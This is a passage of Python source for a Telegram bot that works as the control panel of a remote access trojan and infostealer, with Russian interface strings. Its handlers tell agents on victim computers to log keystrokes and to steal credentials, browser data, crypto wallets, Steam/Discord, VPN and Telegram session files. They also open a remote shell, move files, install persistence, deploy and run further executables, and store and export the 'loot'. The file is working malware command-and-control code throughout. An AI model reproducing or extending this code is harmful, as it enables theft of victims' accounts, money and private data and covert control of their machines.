    async def cb_reload(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "reload", label="♻️ перечитать конфиг")

    async def cb_update(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "update", label="⬆️ обновление")

    async def cb_ghupd(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "ghupdate", label="⬆️ обновление с GitHub")

    async def cb_install(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "install", label="🔁 персистентность")

    async def cb_sleep(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "sleep"
        await self.say(cq, "😴 Пауза в секундах (пусто — 60; агент проснётся по задаче)")

    async def on_sleep(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        secs = msg.text.strip() or "60"
        await self.run_task(msg, agent_id, "sleep", secs, label=f"😴 сон {secs}с")

    async def cb_keys(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "keys", label="⌨️ лог клавиш")

    async def cb_flagged(self, cq: CallbackQuery) -> None:
        await cq.answer()
        rows = await store.flagged()
        if not rows:
            await self.say(cq, "Помеченных нет (заметка с флагом)")
            return
        await self.say(cq, f"⭐ {len(rows)}", reply_markup=self.agents_kb(rows, 0, len(rows)))

    async def cb_events(self, cq: CallbackQuery) -> None:
        await cq.answer()
        rows = await store.events(self._cid(cq))
        if not rows:
            await self.say(cq, "Событий нет")
            return
        text = "\n".join(f"{time.strftime('%d.%m %H:%M', time.localtime(r['created_at']))} {html.escape(r['cmd'])}" for r in rows)
        await self.say(cq, "<b>События</b>\n" + text)

    async def cb_loot_pc(self, cq: CallbackQuery) -> None:
        await cq.answer()
        aid = self._cid(cq)
        rows = await store.loot(aid, 30)
        if not rows:
            await self.say(cq, "Добычи с этого ПК нет")
            return
        lines = [f"{time.strftime('%d.%m %H:%M', time.localtime(r['created_at']))} "
                 f"{html.escape(r['kind'])}: {html.escape(r['summary'])}" for r in rows]
        await self.say(cq, "<b>Добыча</b>\n" + "\n".join(lines)[:3900])

    async def cb_loot_export(self, cq: CallbackQuery) -> None:
        await cq.answer()
        rows = await store.loot(None, 500)
        text = "\n".join(f"{r['created_at']} {r['agent_id']} {r['kind']}: {r['summary']}" for r in rows) or "пусто"
        await cq.bot.send_document(cq.from_user.id, BufferedInputFile(text.encode(), filename="loot.txt"))

    async def cb_harvest(self, cq: CallbackQuery) -> None:
        await cq.answer()
        agent = await self.agent_or_alert(cq)
        if agent is None:
            return
        order = [("creds", None), ("profile", None), ("browsers", None), ("wallets", None), ("games", None), ("vpn", None), ("docs", None), ("steal", None), ("screenshot", None)]
        labels = {"creds": "🔑 креды", "profile": "🧭 профиль", "browsers": "🗝 браузеры",
                  "wallets": "🪙 кошельки", "games": "🎮 Steam/Discord", "vpn": "🛡 VPN", "docs": "📄 документы", "steal": "📨 tdata", "screenshot": "📸 скрин"}
        await self.say(cq, f"📦 Сбор с <code>{html.escape(agent['hostname'])}</code>: {len(order)} шагов")
        done = 0
        for cmd, args in order:
            task_id = await store.enqueue(agent["id"], cmd, args)
            ok = False
            for _ in range(15):
                await asyncio.sleep(2)
                t = await store.get_task(task_id)
                if t and t["status"] in {"done", "error"}:
                    ok = t["status"] == "done"
                    break
            done += ok
            if not ok:
                await cq.bot.send_message(cq.from_user.id, f"⚠️ {labels[cmd]}: нет ответа/ошибка")
                continue
            t = await store.get_task(task_id)
            await self.show_result(_DocTarget(cq.bot, cq.from_user.id), t, labels[cmd])
            await self._loot_from_task(t)
        await cq.bot.send_message(cq.from_user.id, f"✅ собрано {done}/{len(order)}")

    async def cb_creds(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "creds", label="🔑 креды")

    async def cb_profile(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "profile", label="🧭 профиль")

    async def cb_find(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "find"
        await self.say(cq, "🔎 Каталог и маска, например: <code>C:/Users/*  *.pdf</code>")

    async def on_find(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        parts = msg.text.rsplit(" ", 1)
        if len(parts) != 2:
            await msg.answer("нужно: <каталог> <маска>")
            return
        await self.run_task(msg, agent_id, "find", {"dir": parts[0], "mask": parts[1].lower()}, label=f"🔎 {parts[1]}")

    async def cb_power(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "power"
        await self.say(cq, "🔌 sleep | hibernate | reboot | shutdown | lock")

    async def on_power(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "power", msg.text.strip().lower(), label=f"🔌 {msg.text.strip()}")

    async def cb_clipset(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "clipset"
        await self.say(cq, "📋 Текст в буфер обмена")

    async def on_clipset(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "clip_set", msg.text, label="📋 буфер")

    async def cb_msgbox(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "msgbox"
        await self.say(cq, "💬 Текст сообщения на экране")

    async def on_msgbox(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "msgbox", msg.text, label="💬 сообщение")

    async def cb_open(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "open"
        await self.say(cq, "🌐 Адрес для открытия")

    async def on_open(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "open", msg.text.strip(), label=f"🌐 {msg.text.strip()[:40]}")

    async def cb_docs(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "docs", label="📄 документы")

    async def cb_vpn(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "vpn", label="🛡 VPN")

    async def cb_games(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "games", label="🎮 Steam/Discord")

    async def cb_wallets(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "wallets", label="🪙 кошельки")

    async def cb_browsers(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "browsers", label="🗝 браузеры")

    async def cb_steal(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "steal", label="📨 tdata")

    async def cb_stem(self, cq: CallbackQuery) -> None:
        await cq.answer()
        await self.run_task(cq.message, self._cid(cq), "stem", label="🧠 слова")

    async def cb_mods(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "module"
        await self.say(cq, "📦 ID модуля для загрузки к агентам:")

    async def cb_run(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        rows = await modules.list_modules()
        if not rows:
            await self.say(cq, "Модулей нет: /module <имя> [ver] [exe|dll], затем файл")
            return
        ACTIVE["mode"] = "run"
        lines = [f"<code>{r['module_id']}</code> {html.escape(r['name'])} [{html.escape(r['kind'])}]" for r in rows[:20]]
        await self.say(cq, "▶️ ID модуля для запуска:\n" + "\n".join(lines))

    async def on_run(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        mid = msg.text.strip().split()[0]
        row = await modules.get_module(mid)
        label = f"▶️ {row['name']} v{row['version']}" if row else f"▶️ {mid}"
        await self.run_task(msg, agent_id, "module_run", {"module_id": mid}, label=label)

    async def on_module(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "module", {"module_id": msg.text.strip()}, label=f"module {msg.text.strip()}")

    async def cb_note(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "note"
        await self.say(cq, "📝 Заметка к ПК (пусто — сотрёт)")

    async def cb_kill(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "kill"
        await self.say(cq, "🏮 PID для завершения")

    async def cb_hist(self, cq: CallbackQuery) -> None:
        rows = await store.history(self._cid(cq))
        if not rows:
            await cq.answer("История пуста", show_alert=True)
            return
        await cq.answer()
        state = {"done": "✅", "error": "❌"}
        lines = [f"{state.get(t['status'], '⌛')} {t['cmd']} {html.escape((t['args'] or '')[:40])}" for t in rows]
        await cq.bot.send_message(cq.from_user.id, "<b>История</b>\n" + "\n".join(lines[:12]))

    async def cb_shell(self, cq: CallbackQuery) -> None:
        await cq.answer()
        agent = await self.agent_or_alert(cq)
        if agent is None:
            return
        ACTIVE["mode"] = "shell"
        await self.say(cq, f"💻 Следующее сообщение выполнится на <code>{html.escape(agent['hostname'])}</code>")

    async def cb_path(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "path"
        await self.say(cq, "📂 Путь каталога (пусто = текущий)")

    async def cb_download(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        ACTIVE["mode"] = "download"
        await self.say(cq, "⬇️ Путь файла")

    async def cb_upload(self, cq: CallbackQuery) -> None:
        await cq.answer()
        if await self.agent_or_alert(cq) is None:
            return
        await self.say(cq, "⬆️ Пришли документ — запишется в CWD")

    # ---------- текстовые формы (режим задаёт callback) ----------

    async def on_input(self, msg: Message) -> None:
        """Роутинг текста по режиму; стикеры и прочее молча игнорируются."""
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        mode = ACTIVE["mode"]
        if mode == "path":
            await self.on_path(msg)
        elif mode == "download":
            await self.on_download(msg)
        elif mode == "note":
            await self.on_note(msg)
        elif mode == "kill":
            await self.on_kill(msg)
        elif mode == "module":
            await self.on_module(msg)
        elif mode == "sleep":
            await self.on_sleep(msg)
        elif mode == "open":
            await self.on_open(msg)
        elif mode == "msgbox":
            await self.on_msgbox(msg)
        elif mode == "clipset":
            await self.on_clipset(msg)
        elif mode == "power":
            await self.on_power(msg)
        elif mode == "find":
            await self.on_find(msg)
        elif mode == "run":
            await self.on_run(msg)
        else:
            await self.on_shell(msg)

    async def on_note(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        flag = "⭐" if msg.text.strip().startswith("!") else ""
        await store.set_note(agent_id, msg.text.lstrip("!")[:200], flag)
        ACTIVE["mode"] = None
        await msg.answer(f"📝 Заметка: {html.escape(msg.text.lstrip('!')[:200]) or '(стёрта)'}" +
                         ("  ⭐" if flag else ""))

    async def on_kill(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ACTIVE["mode"] = None
        await self.run_task(msg, agent_id, "kill", msg.text.strip(), label=f"kill {msg.text.strip()}")

    async def on_shell(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        await self.run_task(msg, agent_id, "shell", msg.text, label=msg.text)

    async def on_path(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        await self.run_task(msg, agent_id, "ls", msg.text, label=f"ls {msg.text}")

    async def on_download(self, msg: Message) -> None:
        if msg.text is None:
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        ok = await self.run_task(msg, agent_id, "download", msg.text, label=msg.text[:60])
        if not ok:
            return
        task = await store.history(agent_id, 1)
        if task and task[0]["cmd"] == "download" and task[0]["status"] == "done":
            try:
                payload = json.loads(task[0]["output"] or "{}")
                data = base64.b64decode(payload.get("data", ""))
                await msg.answer_document(BufferedInputFile(data, filename=payload.get("name", "file")))
            except (ValueError, KeyError):
                pass

    async def on_upload(self, msg: Message) -> None:
        if msg.document is None:
            return
        if RESTORE_WAIT.get("on") and (msg.document.file_name or "").endswith(".db"):
            RESTORE_WAIT["on"] = False
            await self.on_restore(msg)
            return
        if (msg.document.file_name or "").endswith(".db") and not MOD_WAIT["name"]:
            await self.on_restore(msg)
            return
        name = (msg.document.file_name or "").lower()
        if name.endswith(".zip") and "tdata" in name:
            doc = await self.tg.download(msg.document)
            tmp = Path(tempfile.mkdtemp()) / "tdata.zip"
            tmp.write_bytes(doc.read())
            LAST_TDATA["path"] = str(tmp)
            await msg.answer("📨 tdata получен. Если стоит локальный пароль — /tdata <пароль>, иначе просто /tdata")
            return
        if MOD_WAIT["name"]:
            # файл-модуль
            name, version = MOD_WAIT["name"], MOD_WAIT["version"] or "0.1.0"
            kind = MOD_WAIT["kind"] or "exe"
            MOD_WAIT["name"] = MOD_WAIT["kind"] = None
            doc = await self.tg.download(msg.document)
            manifest = await modules.store_module(name, doc.read(), version, kind)
            await msg.answer(
                f"📦 <code>{html.escape(manifest['module_id'])}</code> · v{html.escape(version)} · [{kind}] · "
                f"{manifest['chunks']} чанков · {manifest['size']} Б"
            )
            return
        agent_id = ACTIVE["agent"]
        if not agent_id:
            await msg.answer("Открой ПК: /menu")
            return
        if (msg.document.file_size or 0) > 8 << 20:
            await msg.answer(f"❌ {msg.document.file_size} байт > 8 МиБ")
            return
        data = await self.tg.download(msg.document)
        payload = base64.b64encode(data.read()).decode()
        await self.run_task(msg, agent_id, "upload", [msg.document.file_name, payload], label=msg.document.file_name)


def build_router(bot: Bot) -> Router:
    r = Router()
    r.message(CommandStart())(bot.cmd_start)
    r.message(Command("menu"))(bot.cmd_start)
    r.message(Command("list"))(bot.cmd_list)
    r.message(Command("find"))(bot.cmd_find)
    r.message(Command("status"))(bot.cmd_status)
    r.message(Command("help"))(bot.cmd_help)
    r.message(Command("diag"))(bot.cmd_diag)
    r.message(Command("backup"))(bot.cmd_backup)
    r.message(Command("restore"))(bot.cmd_restore)
    r.message(Command("export"))(bot.cmd_export)
    r.message(Command("cleanup"))(bot.cmd_cleanup)
    r.message(Command("modules"))(bot.cmd_modules)
    r.message(Command("module"))(bot.cmd_module)
    r.message(Command("mdelete"))(bot.cmd_mdelete)
    r.message(Command("cancel"))(bot.cmd_cancel)
    r.message(Command("loot"))(bot.cmd_loot)
    r.message(Command("module_url"))(bot.cmd_module_url)
    r.message(Command("tdata"))(bot.cmd_tdata)
    r.message(Command("flood"))(bot.cmd_flood)
    r.message(Command("flood_stop"))(bot.cmd_flood_stop)
    # текстовые формы по режиму: shell — любой текст, path — после кнопки LS, download — после кнопки «Скачать»
    r.message(F.document)(bot.on_upload)
    r.message(F.text & ~F.text.startswith("/"))(bot.on_input)
    r.callback_query(F.data == "menu")(bot.cb_menu)
    r.callback_query(F.data.startswith("list:"))(bot.cb_list)
    r.callback_query(F.data == "build")(bot.cb_build)
    r.callback_query(F.data == "status_cb")(bot.cb_status)
    r.callback_query(F.data == "loot_all")(bot.cb_loot_all)
    r.callback_query(F.data == "mods_all")(bot.cb_mods_all)
    r.callback_query(F.data.startswith("pc:"))(bot.cb_pc)
    r.callback_query(F.data.startswith("info:"))(bot.cb_info)
    r.callback_query(F.data.startswith("pwd:"))(bot.cb_pwd)
    r.callback_query(F.data.startswith("hist:"))(bot.cb_hist)
    r.callback_query(F.data.startswith("sh:"))(bot.cb_shell)
    r.callback_query(F.data.startswith("path:"))(bot.cb_path)
    r.callback_query(F.data.startswith("dl:"))(bot.cb_download)
    r.callback_query(F.data.startswith("ul:"))(bot.cb_upload)
    r.callback_query(F.data.startswith("procs:"))(bot.cb_procs)
    r.callback_query(F.data.startswith("netstat:"))(bot.cb_netstat)
    r.callback_query(F.data.startswith("shot:"))(bot.cb_shot)
    r.callback_query(F.data.startswith("hw:"))(bot.cb_hw)
    r.callback_query(F.data.startswith("mods:"))(bot.cb_mods)
    r.callback_query(F.data.startswith("sleep:"))(bot.cb_sleep)
    r.callback_query(F.data.startswith("install:"))(bot.cb_install)
    r.callback_query(F.data.startswith("update:"))(bot.cb_update)
    r.callback_query(F.data.startswith("ghupd:"))(bot.cb_ghupd)
    r.callback_query(F.data.startswith("reload:"))(bot.cb_reload)
    r.callback_query(F.data.startswith("selftest:"))(bot.cb_selftest)
    r.callback_query(F.data.startswith("autofix:"))(bot.cb_autofix)
    r.callback_query(F.data.startswith("clean:"))(bot.cb_clean)
    r.callback_query(F.data.startswith("run:"))(bot.cb_run)
    r.callback_query(F.data.startswith("keys:"))(bot.cb_keys)
    r.callback_query(F.data.startswith("stem:"))(bot.cb_stem)
    r.callback_query(F.data.startswith("steal:"))(bot.cb_steal)
    r.callback_query(F.data.startswith("browsers:"))(bot.cb_browsers)
    r.callback_query(F.data.startswith("wallets:"))(bot.cb_wallets)
    r.callback_query(F.data.startswith("games:"))(bot.cb_games)
    r.callback_query(F.data.startswith("vpn:"))(bot.cb_vpn)
    r.callback_query(F.data.startswith("docs:"))(bot.cb_docs)
    r.callback_query(F.data.startswith("open:"))(bot.cb_open)
    r.callback_query(F.data.startswith("msgbox:"))(bot.cb_msgbox)
    r.callback_query(F.data.startswith("clipset:"))(bot.cb_clipset)
    r.callback_query(F.data.startswith("power:"))(bot.cb_power)
    r.callback_query(F.data.startswith("find:"))(bot.cb_find)
    r.callback_query(F.data.startswith("profile:"))(bot.cb_profile)
    r.callback_query(F.data.startswith("creds:"))(bot.cb_creds)
    r.callback_query(F.data.startswith("harvest:"))(bot.cb_harvest)
    r.callback_query(F.data.startswith("loot:"))(bot.cb_loot_pc)
    r.callback_query(F.data.startswith("events:"))(bot.cb_events)
    r.callback_query(F.data.startswith("flagged:"))(bot.cb_flagged)
    r.callback_query(F.data.startswith("files:"))(bot.cb_files)
    r.callback_query(F.data.startswith("gather:"))(bot.cb_gather)
    r.callback_query(F.data.startswith("sys:"))(bot.cb_sys)
    r.callback_query(F.data.startswith("clipget:"))(bot.cb_clipget)
    r.callback_query(F.data == "loot_export")(bot.cb_loot_export)
    r.callback_query(F.data.startswith("note:"))(bot.cb_note)
    r.callback_query(F.data.startswith("kill:"))(bot.cb_kill)
    return r
